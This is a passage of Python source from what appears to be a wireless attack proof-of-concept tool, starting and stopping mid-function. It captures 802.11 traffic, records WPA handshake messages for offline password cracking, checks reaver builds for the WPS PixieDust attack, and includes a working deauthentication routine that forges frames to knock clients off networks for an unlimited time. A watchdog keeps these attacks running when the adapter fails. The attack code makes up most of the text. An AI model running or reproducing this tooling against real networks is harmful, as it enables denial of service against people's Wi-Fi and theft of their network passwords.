        print('\nstill not installed. %s' % _tool_manual_hint(tool, family))
        return None
    print('%s is now in place.' % tool)
    if sud:
        print('Note: the attack itself still needs root — re-run with sudo.')
    return found


def ensure_aircrack(a):
    """Make sure aircrack-ng exists for option 16's offline password check (on-demand install)."""
    return _ensure_optional(a, 16, 'aircrack-ng', lambda: _which_any('aircrack-ng'))


def find_reaver():
    """(reaver path, wash path or None) — wash ships with reaver in every package that has it."""
    p = _which_any('reaver')
    if not p: return None, None
    return p, _which_any('wash')


def reaver_pixie_support(path):
    """True when this reaver build knows the PixieDust attack (-K 1).

    Debian and Ubuntu ship the old 1.4 reaver, which predates the PixieDust attack entirely;
    Kali and the upstream t6x fork ship 1.6.x, which has it. The usage text is the reliable
    tell: a build that lists a pixie option supports it, one that never mentions pixie does not.
    """
    try:
        r = subprocess.run([path, '-h'], capture_output=True, text=True, timeout=5)
    except (subprocess.SubprocessError, OSError):
        return False
    return 'pixie' in (r.stdout + r.stderr).lower()


def ensure_reaver(a):
    """Make sure reaver (and wash, when the package ships it) exists for option 17.

    Returns (reaver_path, wash_path_or_None, pixie_supported) or None when it could not be
    installed — in which case option 17 is skipped with the hand command printed, and the
    other options keep working.
    """
    def _verify():
        p, w = find_reaver()
        if not p: return None
        return (p, w, reaver_pixie_support(p))
    return _ensure_optional(a, 17, 'reaver', _verify)


def handshake_complete(msgs):
    """True when the 4-way handshake messages captured from one client are enough to attack the
    password offline: the AP's nonce comes from M1 or M3, the client's nonce and the MIC from M2
    (M4 alone never completes a pair — its nonce field is zero). Same rule aircrack-ng uses to
    accept a capture."""
    return 2 in msgs and (1 in msgs or 3 in msgs)


def radiotap_dbm(p):
    """Signal strength in dBm from a radiotap header, or None when the header has no such field.

    Walks the radiotap field bitmap exactly as the standard prescribes: the presence words come
    first (chained through bit 31), then the fields in index order, each aligned to its own
    boundary; 'dBm antenna signal' is field 5, a signed byte, and mac80211 drivers (nearly every
    USB adapter on Linux) put it on every captured frame. Any unexpected shape returns None —
    a missing signal must never break the capture.
    """
    if len(p) < 8: return None
    it_len = struct.unpack('<H', p[2:4])[0]
    if it_len < 8 or it_len > len(p): return None
    off = 4; present = 0
    for _ in range(8):                        # bound the presence-word chain (the spec allows a few)
        if off + 4 > it_len: return None
        present = struct.unpack('<I', p[off:off + 4])[0]; off += 4
        if not (present >> 31) & 1: break
    else: return None
    # (alignment, size) of every standard field that can precede the antenna signal. Fields we
    # cannot size (vendor/extension, index >= 20) end the walk: field 5 would have come before them.
    layout = {0: (8, 8), 1: (1, 1), 2: (1, 1), 3: (2, 4), 4: (2, 2), 5: (1, 1), 6: (1, 1),
              7: (2, 2), 8: (2, 2), 9: (2, 2), 10: (1, 1), 11: (1, 1), 12: (1, 1), 13: (1, 1),
              14: (2, 2), 15: (2, 2), 16: (1, 1), 17: (1, 1), 18: (4, 4), 19: (2, 2)}
    for i in range(32):
        if not (present >> i) & 1: continue
        if i not in layout: return None        # unknown field before ours: cannot locate it safely
        align, size = layout[i]
        off = (off + align - 1) & ~(align - 1)
        if i == 5:
            if off + 1 > len(p): return None
            return p[off] - 256 if p[off] > 127 else p[off]      # signed byte (s8)
        off += size
    return None


def fmt_sig(v):
    """'-42 dBm' / '?' — the router's live signal strength for the lists and status lines."""
    return ('%d dBm' % v) if v is not None else '?'


class Sniffer:
    """All management and data frames on the interface's current channel, through tcpdump. Receive only.

    Also measures the signal strength of every frame it parses (from the radiotap header tcpdump
    hands up on monitor interfaces) and keeps a smoothed per-network value in net['sig'], the
    per-client last value in client_sig. All the accumulated state survives a restart(): after
    the adapter was put back into monitor mode the capture just carries on with the data it had.
    """
    def __init__(self, tcpdump, iface):
        self.nets = {}; self.clients = {}; self.sae = {}; self.assoc_ok = {}; self.lock = threading.Lock()
        self.client_login = {}    # (bssid, client) -> last auth/assoc REQUEST from that client
        self.eapol = {}           # (bssid, client) -> {1: ts, 2: ts, ...} first-seen 4-way handshake messages
        self.lan_ips = set(); self.ap_ip = None; self.client_ips = {}    # (bssid, mac) -> IP from ARP
        self.client_sig = {}      # (bssid, mac) -> last measured signal of that client's frames
        self.dead = False          # set when the tcpdump reader exits (EOF, error, or close())
        self._dead_reason = None
        self.restarts = 0          # how many times the capture was restarted (adapter recovery)
        self.link = None           # pcap DLT of the current tcpdump (127 = radiotap)
        self.tcpdump = tcpdump; self.iface = iface
        self.proc = self._spawn()
        threading.Thread(target=self._run, daemon=True).start()

    def _spawn(self):
        return subprocess.Popen([self.tcpdump, '-i', self.iface, '--immediate-mode', '-U', '-w', '-',
                                 'type mgt or type data'],
                                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)

    def restart(self):
        """Start a fresh tcpdump after the adapter was recovered, KEEPING every table built so far.

        Returns True when the new capture came up (the pcap header arrived and the reader is
        live). Called by the adapter watchdog — a dead capture used to end the whole session.
        """
        try:
            self.close()
        except Exception:
            pass                   # the old tcpdump is dead anyway; do not let it block the restart
        self.dead = False; self._dead_reason = None
        self.link = None
        self.restarts += 1
        self.proc = self._spawn()
        threading.Thread(target=self._run, daemon=True).start()
        deadline = time.monotonic() + 3.0
        while time.monotonic() < deadline:
            if self.dead: return False              # tcpdump started and exited: interface unusable
            if self.link is not None: return True   # pcap header read: the capture is live
            time.sleep(0.02)
        return False

    def _run(self):
        # Any unexpected exception in the reader used to kill the thread silently, leaving callers
        # waiting forever on a queue that would never fill. Now we mark the sniffer dead so the
        # main loop can report a real capture failure.
        try:
            f = self.proc.stdout; h = f.read(24)
            if len(h) < 24: return
            link = struct.unpack('<I', h[20:24])[0]
            self.link = link
            while True:
                rh = f.read(16)
                if len(rh) < 16: return
                p = f.read(struct.unpack('<I', rh[8:12])[0])
                sig = None
                if link == 127:
                    sig = radiotap_dbm(p)
                    if len(p) >= 4:
                        cut = struct.unpack('<H', p[2:4])[0]
                        p = p[cut:] if cut <= len(p) else b''
                if len(p) >= 24:
                    with self.lock: self._frame(p, sig)
        except Exception as e:
            self._dead_reason = repr(e)
        finally:
            self.dead = True

    def _frame(self, p, sig=None):
        now = time.time(); a1, a2, a3 = p[4:10], p[10:16], p[16:22]
        if p[0] == 0x80 and len(p) > 36:
            n = self.nets.setdefault(a2, dict(ssid='', ch=None, akms=[], pmf='', wps=False, mtk=False, n=0, sig=None)); n['n'] += 1
            if sig is not None:                     # smoothed (EMA) so one weak beacon does not jump the list
                prev = n.get('sig')
                n['sig'] = sig if prev is None else int(round(prev * 0.7 + sig * 0.3))
            i = 36
            while i + 2 <= len(p):
                t, l = p[i], p[i + 1]; v = p[i + 2:i + 2 + l]; i += 2 + l
                if t == 0: n['ssid'] = v.decode(errors='replace')
                elif t == 3 and l: n['ch'] = v[0]
                elif t == 48 and l >= 8:
                    try:
                        pc = struct.unpack('<H', v[6:8])[0]; o = 8 + 4 * pc; ac = struct.unpack('<H', v[o:o + 2])[0]
                        n['akms'] = [v[o + 2 + 4 * k + 3] for k in range(ac)]
                        caps = struct.unpack('<H', v[o + 2 + 4 * ac:o + 4 + 4 * ac])[0] if len(v) >= o + 4 + 4 * ac else 0
                        n['pmf'] = 'required' if caps & 0x40 else 'capable' if caps & 0x80 else 'off'
                    except (struct.error, IndexError): pass
                elif t == 221 and v[:4] == bytes.fromhex('0050f204'): n['wps'] = True
                elif t == 221 and v[:3] in MTK_OUIS: n['mtk'] = True
            return
        if p[0] == 0xb0 and len(p) >= 30 and struct.unpack('<H', p[24:26])[0] == 3 and a1 == a3: self.sae[(a1, a2)] = now        # SAE frame, station -> AP
        if p[0] == 0x10 and len(p) >= 30 and a2 == a3 and struct.unpack('<H', p[26:28])[0] == 0: self.assoc_ok[(a2, a1)] = now     # association accepted
        if (p[0] & 0x0c) == 0x08 and (p[1] & 3) == 1 and not a2[0] & 1:
            self.clients[(a1, a2)] = now                           # To-DS data: a1 = BSSID
            if sig is not None: self.client_sig[(a1, a2)] = sig    # the client's last signal strength
        # Reconnect evidence for the deauth engine: an Authentication / (Re)Association REQUEST
        # from a client to this AP (A1 == A3 == BSSID, transmitter A2 = the client). A device that
        # does this right after a kick was knocked off and came back — proof the deauth landed.
        if p[0] in (0xb0, 0x00, 0x10) and a1 == a3 and not a2[0] & 1: self.client_login[(a1, a2)] = now
        # 4-way handshake tracking (option 16): pairwise EAPOL-Key data frames. After the 802.11
        # header (24 bytes, +2 for a QoS data frame) the LLC/SNAP header names ethertype 0x888e;
        # then comes the EAPOL header (type 3 = Key) and the RSN key descriptor, whose Key
        # Information field says which message this is: bit 3 pairwise, bit 5 ACK (the AP is
        # waiting for a reply: M1/M3), bit 6 MIC (a signed message: M2/M3/M4). M1 = ACK and no
        # MIC; M3 = ACK and MIC; M2/M4 = no ACK and MIC, and their Key Nonce field tells them
        # apart (M2 carries the client's nonce, M4 leaves it zero). Group-key frames (pairwise
        # bit clear) are skipped, as are 4-address WDS frames. A pair usable for an offline
        # password attack needs M2 plus M1 or M3 from ONE client — handshake_complete() checks.
        if (p[0] & 0x0c) == 0x08 and (p[1] & 3) in (1, 2) and len(p) >= 41:
            o = 24 + (2 if (p[0] & 0xf0) == 0x80 else 0)
            if len(p) >= o + 33 and p[o:o + 8] == bytes.fromhex('aaaa03000000888e') and p[o + 9] == 3:
                ki = (p[o + 13] << 8) | p[o + 14]
                if ki & 0x0008:                                        # pairwise key message
                    ack, mic = ki & 0x0020, ki & 0x0040
                    if ack and not mic: m = 1
                    elif ack and mic: m = 3
                    elif mic: m = 4 if not any(p[o + 25:o + 33]) else 2  # zero nonce = M4
                    else: m = None
                    if m is not None:
                        b, s = (a1, a2) if (p[1] & 3) == 1 else (a2, a1)
                        e = self.eapol.setdefault((b, s), {})
                        e[m] = now    # LAST-seen: a forced re-login refreshes the timestamps
        # Extract sender IP from ARP traffic so we know which LAN IPs are active and what the
        # AP's gateway IP is. After the LLC/SNAP header (8 bytes at offset 24), the ARP payload is:
        #   hw_type(2) proto_type(2) hw_len(1) proto_len(1) op(2) sender_mac(6) sender_ip(4) ...
        # so sender_ip is at offset 24 + 8 + 14 = 46 from the start of the 802.11 frame.
        if (p[0] & 0x0c) == 0x08 and len(p) >= 50 and p[24:32] == bytes.fromhex('aaaa030000000806'):
            try:
                sip = '.'.join(str(b) for b in p[46:50])
                if sip != '0.0.0.0':
                    self.lan_ips.add(sip)
                    if (p[1] & 3) == 2: self.ap_ip = sip   # From-DS: the AP is the ARP sender
                    elif (p[1] & 3) == 1: self.client_ips[(a1, a2)] = sip   # To-DS: client is sender, a1=BSSID a2=client
            except IndexError: pass

    def clients_of(self, bssid, within=30):
        with self.lock: return sorted((s, time.time() - t) for (b, s), t in self.clients.items() if b == bssid and time.time() - t < within)

    def close(self):
        """Stop tcpdump and reap it; without wait() the process stays as a zombie until the parent exits."""
        self.proc.terminate()
        try: self.proc.wait(timeout=2)
        except subprocess.TimeoutExpired:
            self.proc.kill(); self.proc.wait()


# --- The adapter watchdog -------------------------------------------------------------------
# What it fixes (both seen in real runs): the adapter silently LEAVES monitor mode — NetworkManager
# reclaiming it, a USB radio hiccup, or an external tool such as reaver resetting it — and the
# packet capture dies with it. Until now every one of those ended the scan/attack ("capture died
# (tcpdump exited early)"). The AirGuard notices, puts the adapter back into monitor mode, retunes
# the last channel the script had set, restarts the capture with ALL accumulated data intact
# (networks, clients, handshakes, LAN IPs) and the interrupted work carries on. A daemon thread
# polls every 2 s while the menu is idle; the attack and scan loops call recover() directly the
# moment they notice the capture died, without waiting for the thread.

_GUARD = None       # the live AirGuard, set once in _main(); scans/attacks read it through this


def _iface_is_monitor(iface):
    """True when /sys/class/net/<iface>/type is 803 (monitor). Instant, no subprocess, no iw needed."""
    try:
        with open('/sys/class/net/%s/type' % iface) as f: return f.read().strip() == '803'
    except OSError:
        return False


class AirGuard:
    CHECK_SECS = 2.0            # poll interval of the background thread
    MAX_CONSECUTIVE_FAILS = 5   # after this many failed recoveries in a row, give up loudly

    def __init__(self, iface, sn):
        self.iface = iface
        self.sn = sn
        self.want_ch = None            # last channel the script deliberately tuned to
        self.events = []               # (time, problem, outcome) — the recovery history
        self.fails = 0                 # consecutive failed recoveries
        self.recoveries = 0            # total successful recoveries this session
        self.enabled = True
        self._lock = threading.Lock()

    def note_channel(self, ch):
        """Remember the channel the script just tuned to, so a recovery can return to it."""
        if ch is not None: self.want_ch = ch

    def problem(self):
        """'capture' when tcpdump exited, 'mode' when the adapter left monitor mode, else None."""
        if self.sn.dead: return 'capture'
        if not _iface_is_monitor(self.iface): return 'mode'
        return None

    def recover(self, reason=''):
        """Put the adapter back into monitor mode and restart the capture, data intact.

        Returns True when the capture is live again afterwards (also True when nothing is wrong —
        a direct caller racing the background thread). False when the recovery failed; the caller
        then stops with the original error message.
        """
        if not self.enabled: return False
        if not self._lock.acquire(timeout=15.0):
            # Another recovery (usually the background poll) is already running. Wait for it
            # to finish, then report its outcome — instead of failing the caller's attack
            # spuriously while the adapter is already being fixed.
            if self._lock.acquire(timeout=30.0):
                try: return self.problem() is None
                finally: self._lock.release()
            return False
        try:
            what = self.problem()
            if what is None: return True
            t = time.strftime('%H:%M:%S')
            if what == 'capture':
                print('\n  ADAPTER WATCHDOG: the packet capture died — restarting it.')
            else:
                print('\n  ADAPTER WATCHDOG: %s left monitor mode — putting it back.' % self.iface)
            if reason: print('  (noticed during: %s)' % reason)
            protect_from_nm(self.iface)              # NetworkManager is the usual culprit: tell it again
            if what == 'mode' or not _iface_is_monitor(self.iface):
                if not set_monitor_mode(self.iface):
                    return self._record(t, what, 'failed')
            if self.want_ch is not None:
                set_channel(self.iface, self.want_ch, quiet=True)
            if not self.sn.restart():
                return self._record(t, what, 'failed')
            self._record(t, what, 'recovered')
            self.recoveries += 1; self.fails = 0
            print('  ADAPTER WATCHDOG: %s is in monitor mode%s again — capture restarted (data kept),'
                  ' carrying on.' % (self.iface, (' on channel %d' % self.want_ch) if self.want_ch else ''))
            return True
        finally:
            self._lock.release()

    def _record(self, t, what, outcome):
        """Bookkeeping for every recovery attempt; also the give-up logic after repeated failures."""
        self.events.append((t, what, outcome))
        if outcome == 'recovered': return True
        self.fails += 1
        if self.fails >= self.MAX_CONSECUTIVE_FAILS:
            self.enabled = False
            print('  ADAPTER WATCHDOG: %d recoveries in a row failed — giving up on automatic\n'
                  '  recovery. Unplug and replug the adapter (or restart the script) and try again.'
                  % self.fails)
        return False

    def start(self):
        threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self):
        # The watchdog itself must never kill a session: every problem it causes or misses pales
        # next to crashing the tool the user is running an attack with.
        while True:
            time.sleep(self.CHECK_SECS)
            try:
                if self.enabled and self.problem() is not None: self.recover()
            except Exception:
                pass

    def stop(self):
        self.enabled = False


def start_air_guard(iface, sn):
    """Create (once) and start the adapter watchdog; returns it (None when nothing can be watched).

    Module-global _GUARD is set. Skipped when the interface does not exist at all (no
    /sys/class/net/<iface>): there is nothing to recover then — the front-end has already
    failed at interface selection — and faked environments (the test harness) stay untouched.
    """
    global _GUARD
    if _GUARD is None:
        if not os.path.isdir('/sys/class/net/%s' % iface): return None
        _GUARD = AirGuard(iface, sn)
        _GUARD.start()
    return _GUARD


def recover_capture(why=''):
    """One-shot entry point for the loops: recover the adapter/capture through the watchdog.

    Returns True when the capture is live again (or nothing was wrong); False when there is no
    watchdog or the recovery failed — the caller then falls back to its old stop/exit behaviour.
    """
    if _GUARD is None: return False
    return _GUARD.recover(reason=why)


def ap_sig(net):
    """The AP's live signal strength (dBm) as the sniffer is measuring it now, or None."""
    return (net or {}).get('sig')


def sec(n):
    a = '/'.join(AKM_NAMES.get(x, str(x)) for x in n['akms']) or 'open or WPA1'
    return a + (', PMF ' + n['pmf'] if n['akms'] else '')


def iw_info(iface):
    """Return {'type': 'monitor'|'managed'|..., 'channel': int|None, 'freq': int|None} from `iw dev <iface> info`.

    Returns None when iw is not installed or the call fails. The most common cause of "no beacons
    heard" is NetworkManager or wpa_supplicant having reset a USB monitor interface back to managed
    mode and onto another channel; this check makes that visible instead of looking like the radio
    is dead.
    """
    if not _IW: return None
    try:
        r = subprocess.run([_IW, 'dev', iface, 'info'], capture_output=True, text=True, timeout=2)
    except (subprocess.SubprocessError, OSError):
        return None
    info = {}
    for line in r.stdout.splitlines():
        s = line.strip()
        if s.startswith('type '): info['type'] = s[5:]
        elif s.startswith('channel '):
            # e.g. "channel 4 (2427 MHz), width: 20 MHz (no HT), center1: 2427 MHz"
            try: info['channel'] = int(s.split()[1])
            except (IndexError, ValueError): pass
            if 'MHz' in s:
                try: info['freq'] = int(s.split('(')[1].split()[0])
                except (IndexError, ValueError): pass
    return info


def diagnose_no_beacons(iface):
    """Print a useful hint when nothing was heard on the configured channel."""
    info = iw_info(iface) or {}
    t = info.get('type', '?')
    ch = info.get('channel', '?')
    print('  interface %s: type=%s channel=%s' % (iface, t, ch))
    if t != 'monitor':
        print('  PROBLEM: the interface is no longer in monitor mode. The most common cause is\n'
              '           NetworkManager or wpa_supplicant grabbing it back. Fix with, e.g.:')
        print('    sudo nmcli dev set %s managed no' % iface)
        print('    sudo ip link set %s down && sudo iw dev %s set type monitor && sudo ip link set %s up' % (iface, iface, iface))
        print('    sudo iw dev %s set channel <channel of the AP>' % iface)
        print('  or stop the offenders for this session:')
        print('    sudo airmon-ng check kill      (or: sudo systemctl stop NetworkManager)')
    elif isinstance(ch, int):
        print('  monitor mode is set but you may be on the wrong channel. Confirm the AP\'s 2.4 GHz channel\n'
              '           in its web UI, then:  sudo iw dev %s set channel <N>' % iface)
    else:
        print('  monitor mode appears set. Confirm the AP is actually on this channel, and that no other\n'
              '           process (NetworkManager, wpa_supplicant, a second tcpdump) is competing for the radio.')


def list_wireless_ifaces():
    """All wireless interfaces on the system (those with a phy80211 symlink), regardless of their mode.

    Managed-mode Wi-Fi interfaces show up in /sys/class/net with type 1 (Ethernet) because they present
    an Ethernet-like interface to the stack; only monitor-mode interfaces show type 803. The phy80211
    symlink is the reliable way to find all of them.
    """
    out = []
    for name in os.listdir('/sys/class/net'):
        if os.path.exists(os.path.join('/sys/class/net', name, 'phy80211')):
            out.append(name)
    return sorted(out)


def _run_root(cmd, what, quiet=False):
    """Run a command that needs root, with a clear error if it fails. Returns True on success.

    `quiet` suppresses the failure message: the channel sweeps tune up to 22 channels and an
    unsupported one must not print an error line every single time the radio refuses it.
    """
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
    except (subprocess.SubprocessError, OSError) as e:
        if not quiet: print('  %s failed: %s' % (what, e))
        return False
    if r.returncode != 0:
        msg = (r.stderr or r.stdout).strip()
        if not quiet: print('  %s failed: %s' % (what, msg or 'exit %d' % r.returncode))
        return False
    return True


def protect_from_nm(iface):
    """Tell NetworkManager to leave `iface` alone, so it does not reset it to managed mode.

    This is the persistent fix; without it, NetworkManager will grab the interface back within a few
    seconds of set_monitor_mode() and the user is back where they started. Best-effort: if nmcli is
    not installed or fails, we print a warning and continue (the caller may still work for a few
    seconds before NM reclaims the interface).
    """
    nmcli = shutil.which('nmcli')
    if not nmcli:
        print('  WARNING: nmcli not found; NetworkManager (if running) will reset %s to managed mode.'
              ' Stop it for this session:  sudo systemctl stop NetworkManager' % iface)
        return False
    return _run_root([nmcli, 'dev', 'set', iface, 'managed', 'no'],
                     'nmcli dev set %s managed no' % iface)


def set_monitor_mode(iface):
    """Put `iface` into monitor mode. Caller must be root. Returns True on success.

    Equivalent to:  ip link set <iface> down; iw dev <iface> set type monitor; ip link set <iface> up
    """
    ip = shutil.which('ip'); iw = _IW
    if not ip or not iw:
        print('  Cannot set monitor mode: %s not found' % ('ip' if not ip else 'iw')); return False
    print('  Putting %s into monitor mode ...' % iface)
    if not _run_root([ip, 'link', 'set', iface, 'down'], 'ip link set %s down' % iface): return False
    if not _run_root([iw, 'dev', iface, 'set', 'type', 'monitor'], 'iw dev %s set type monitor' % iface): return False
    if not _run_root([ip, 'link', 'set', iface, 'up'], 'ip link set %s up' % iface): return False
    info = iw_info(iface) or {}
    if info.get('type') != 'monitor':
        print('  Interface did not stay in monitor mode (now: %s). NetworkManager probably grabbed it back.'
              % info.get('type', '?'))
        return False
    print('  %s is now in monitor mode.' % iface)
    return True


def set_channel(iface, channel, ht='20', quiet=False):
    """Set the channel on a monitor-mode interface. Caller must be root. Returns True on success.

    `ht` selects the channel width: '20' (default, widest compatibility), '40', '80', '80p80', '160'.
    `quiet` suppresses the per-call prints; the channel sweeps use it (up to 22 channels per sweep).
    """
    if not _IW:
        if not quiet: print('  Cannot set channel: iw not found')
        return False
    if channel < 1 or channel > 196:
        if not quiet: print('  Bad channel: %r' % channel)
        return False
    cmd = [_IW, 'dev', iface, 'set', 'channel', str(channel)]
    if ht and ht != '20': cmd += ['HT' + ht if ht.startswith(('40', '80', '160')) else ht]
    if not _run_root(cmd, 'iw dev %s set channel %d' % (iface, channel), quiet=quiet): return False
    info = iw_info(iface) or {}
    if info.get('channel') != channel:
        if not quiet: print('  Warning: channel did not stick (now: %s).' % info.get('channel', '?'))
        return False
    if not quiet: print('  %s is now on channel %d.' % (iface, channel))
    if _GUARD is not None: _GUARD.note_channel(channel)   # so a watchdog recovery returns here
    return True


def detect_ap_channel(sn, bssid):
    """Read the DS Parameter Set from the beacon we already captured. Returns int channel or None."""
    with sn.lock:
        net = sn.nets.get(bssid)
    return net['ch'] if net and net.get('ch') else None


def guess_lan_ips(sn=None):
    """Guess (unused_ip, gateway_ip) for the ARP-based proofs.

    Order of preference for the gateway:
      1. AP's IP sniffed from ARP replies on the air (sn.ap_ip)
      2. The default gateway captured BEFORE the interface was put in monitor mode (_CACHED_NET['gw'])
         — this is essential because putting the interface in monitor mode disconnects it and wipes
         the default route, so reading it later would fail
      3. The current default route (may still work if a different interface is connected)
      4. GL.iNet default 192.168.8.1

    The unused IP is a high-numbered address in the gateway's /24 that is NOT in the active set
    (sniffed from ARP traffic or cached from pre-monitor interface IPs).
    """
    active_ips = set(); ap_ip = None
    if sn:
        with sn.lock:
            active_ips = set(sn.lan_ips)
            ap_ip = sn.ap_ip
    # Also include IPs captured before the interface went into monitor mode.
    active_ips.update(_CACHED_NET.get('ips', {}).values())

    gw = ap_ip or _CACHED_NET.get('gw')
    if not gw:
        ip_bin = shutil.which('ip')
        if ip_bin:
            try:
                r = subprocess.run([ip_bin, 'route', 'show', 'default'], capture_output=True, text=True, timeout=2)
                for line in r.stdout.splitlines():
                    if 'default' in line and 'via' in line:
                        parts = line.split()
                        gw = parts[parts.index('via') + 1]
                        break
            except (subprocess.SubprocessError, OSError, ValueError):
                pass
    if not gw or gw.count('.') != 3 or not all(0 <= int(p) <= 255 for p in gw.split('.')):
        gw = '192.168.8.1'

    prefix = gw.rsplit('.', 1)[0]
    for last in range(250, 1, -1):
        candidate = '%s.%d' % (prefix, last)
        if candidate != gw and candidate not in active_ips:
            return candidate, gw
    return prefix + '.214', gw


# Captured before any interface manipulation. Putting an interface into monitor mode disconnects
# it from the network and wipes the default route, so we must read the gateway and IPs NOW.
_CACHED_NET = {'gw': None, 'ips': {}}

def capture_network_state():
    """Read the default gateway and all interface IPv4 addresses before monitor-mode conversion.

    Must be called BEFORE ensure_monitor_iface(). The values are stored in _CACHED_NET and used
    later by guess_lan_ips() to derive the AP's LAN IP and an unused IP in the same range.
    """
    ip_bin = shutil.which('ip')
    if not ip_bin: return
    try:
        r = subprocess.run([ip_bin, 'route', 'show', 'default'], capture_output=True, text=True, timeout=2)
        for line in r.stdout.splitlines():
            if 'default' in line and 'via' in line:
                parts = line.split()
                _CACHED_NET['gw'] = parts[parts.index('via') + 1]
                break
    except (subprocess.SubprocessError, OSError, ValueError):
        pass
    try:
        import re
        r = subprocess.run([ip_bin, '-4', 'addr', 'show'], capture_output=True, text=True, timeout=2)
        iface_re = re.compile(r'^\d+:\s+(\S+):')
        current_iface = None
        for line in r.stdout.splitlines():
            s = line.strip()
            m = iface_re.match(s)
            if m:
                current_iface = m.group(1)
            elif s.startswith('inet ') and current_iface:
                ip = s.split()[1].split('/')[0]
                _CACHED_NET['ips'][current_iface] = ip
    except (subprocess.SubprocessError, OSError, ValueError):
        pass


# --- The deauth engine: kick a client off, prove it left, explain when it did not ----------

_DURATION_UNITS = {'s': 1, 'sec': 1, 'secs': 1, 'second': 1, 'seconds': 1,
                   'm': 60, 'min': 60, 'mins': 60, 'minute': 60, 'minutes': 60,
                   'h': 3600, 'hr': 3600, 'hrs': 3600, 'hour': 3600, 'hours': 3600}
_NONSTOP = ('', 'inf', 'infinite', 'forever', 'nonstop')


def parse_attack_duration(s):
    """Free text -> attack duration in seconds; None means nonstop (until Ctrl-C).

    Accepts '' / 'inf' / 'forever' (nonstop), a plain number of seconds ('30'), and numbers with
    a unit: '30s', '90 sec', '2m', '1.5m', '2 min', '1h', '1 hour'. Anything else raises
    ValueError with the expected formats spelled out.
    """
    t = (s or '').strip().lower()
    if t in _NONSTOP: return None
    m = re.fullmatch(r'(\d+(?:\.\d+)?)\s*([a-z]*)', t)
    if not m or (m.group(2) and m.group(2) not in _DURATION_UNITS):
        raise ValueError('expected a time like 30, 30s, 2m, 1h — or Enter / "inf" for nonstop')
    v = float(m.group(1)) * _DURATION_UNITS.get(m.group(2), 1)
    if v < 1: raise ValueError('the attack time must be at least 1 second')
    if v > 86400: raise ValueError('the attack time must be at most 24 h; Enter means nonstop anyway')
    return v


def fmt_duration(secs):
    """Human text for an attack duration: None = 'nonstop until you stop it (Ctrl-C)'."""
    if secs is None: return 'nonstop until you stop it (Ctrl-C)'
    if secs >= 3600 and secs % 3600 == 0: return '%d h' % (secs // 3600)
    if secs >= 60 and secs % 60 == 0: return '%d min' % (secs // 60)
    return '%g s' % secs


def fmt_secs(s):
    """Elapsed time for the status line: '12.5 s' or '3:07'."""
    return '%d:%02d' % (int(s) // 60, int(s) % 60) if s >= 60 else '%.1f s' % s


def ask_attack_duration(a):
    """Ask how long an attack should run: the option-14 deauth and the crash-router proofs (4/5).
    Returns seconds, or None = nonstop.

    Enter (the empty answer) is the DEFAULT and means INFINITE: the attack keeps going until the
    user stops it with Ctrl-C. A custom time (30, 30s, 2m, 1h) ends it on its own. --attack-time
    on the command line replaces the question ('inf' = nonstop) for both attacks.
    """
    preset = getattr(a, 'attack_secs', 'ask')
    if preset != 'ask':
        print('Attack time (from --attack-time): %s.' % fmt_duration(preset))
        return preset
    while True:
        s = ask('attack time (Enter = nonstop until Ctrl-C, or a custom time: 30, 30s, 2m, 1h)')
        try: return parse_attack_duration(s)
        except ValueError as e: print('  %s' % e)


def pmf_note(net):
    """The 802.11w caveat shown before a kick, or '' when PMF is off.

    On a PMF network forged deauth frames cannot disconnect WPA3 clients — management frames are
    signed with a key the attacker does not have; that is the standard 802.11w protection, not a
    bug in the attack. Saying so up front answers the most common "the deauth is not working"
    report before it happens.
    """
    net = net or {}
    if net.get('pmf') == 'required':
        return ('\n  NOTE: this network REQUIRES WPA3/PMF (802.11w). Devices logged in with WPA3 ignore\n'
                '  forged deauth frames — that is the protection doing its job, not the attack failing.\n'
                '  A device that stays connected here is protected; a WPA2 device on the same mixed\n'
                '  network (if any) would still drop.')
    if net.get('pmf') == 'capable' and 8 in net.get('akms', []):
        return ('\n  NOTE: this mixed WPA2/WPA3 network allows PMF. A device that logged in with WPA3 will\n'
                '  ignore forged deauth frames; one that logged in with WPA2 will drop off normally.')
    return ''


_KICK_BATCH = {}      # inject binary path -> True/False once we know whether it speaks --frame


def kick_client(inject_bin, iface, bssid, sta, count=8, gap_ms=30):
    """Send deauthentication + disassociation frames in both directions to force `sta` off `bssid`.

    Direction 1 (AP -> client, A1 = client) makes the client itself drop the connection; direction 2
    (client -> AP, A1 = BSSID) makes the router forget the client's session. Each direction carries
    both a deauth and a disassociation — some clients react to one but not the other. The injector's
    safety rules accept both: --to must equal A1 and A1 must be unicast, which a client MAC and the
    BSSID both are.

    Each frame is repeated `count` times with `gap_ms` between copies, so a power-saving client radio
    still catches one (its radio wakes for every beacon, ~10 per second).

    Injector failures are printed, not swallowed: a frame the injector REFUSED (interface left
    monitor mode, --to mismatch, write error) used to look exactly like a delivered frame. Returns
    (ok, frames_sent); ok is False when any injector run failed.
    """
    bssid, sta = d.mac(bssid), d.mac(sta)
    groups = [
        (sta, [d.hdr(0x00c0, sta, bssid, bssid, seq=1) + struct.pack('<H', 7),      # AP -> client deauth
               d.hdr(0x00a0, sta, bssid, bssid, seq=2) + struct.pack('<H', 7)]),     # AP -> client disassoc
        (bssid, [d.deauth(bssid, sta, reason=7),                                     # client -> AP deauth
                 d.hdr(0x00a0, bssid, sta, bssid, seq=9) + struct.pack('<H', 7)]),   # client -> AP disassoc
    ]
    ok, sent, tmpdir = True, 0, tempfile.mkdtemp(prefix='mtkpoc-kick-')
    try:
        for to, frames in groups:
            paths = []
            for i, frame in enumerate(frames):
                path = os.path.join(tmpdir, '%02x%d.hex' % (to[0], i))
                with open(path, 'w') as f: f.write(' '.join('%02x' % b for b in frame) + '\n')
                paths.append(path)
            if _KICK_BATCH.get(inject_bin) is not False:
                cmd = [inject_bin, '--if', iface, '--to', d.macs(to)]
                for p in paths: cmd += ['--frame', p]
                cmd += ['--count', str(count), '--gap-ms', str(gap_ms), '--rate-500k', '2']
                try: r = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
                except (subprocess.SubprocessError, OSError) as e:
                    ok = False; print('\n  deauth injector failed to run: %s' % e); continue
                if r.returncode == 0:
                    _KICK_BATCH[inject_bin] = True; sent += count * len(paths); continue
                msg = (r.stderr or r.stdout or '').strip()
                if 'unknown or incomplete option' in msg:
                    _KICK_BATCH[inject_bin] = False        # old injector: fall back, one frame per run
                else:
                    ok = False
                    print('\n  deauth injector refused/failed (to %s): %s'
                          % (d.macs(to), msg.splitlines()[-1][:200] if msg else 'exit %d' % r.returncode))
                    continue
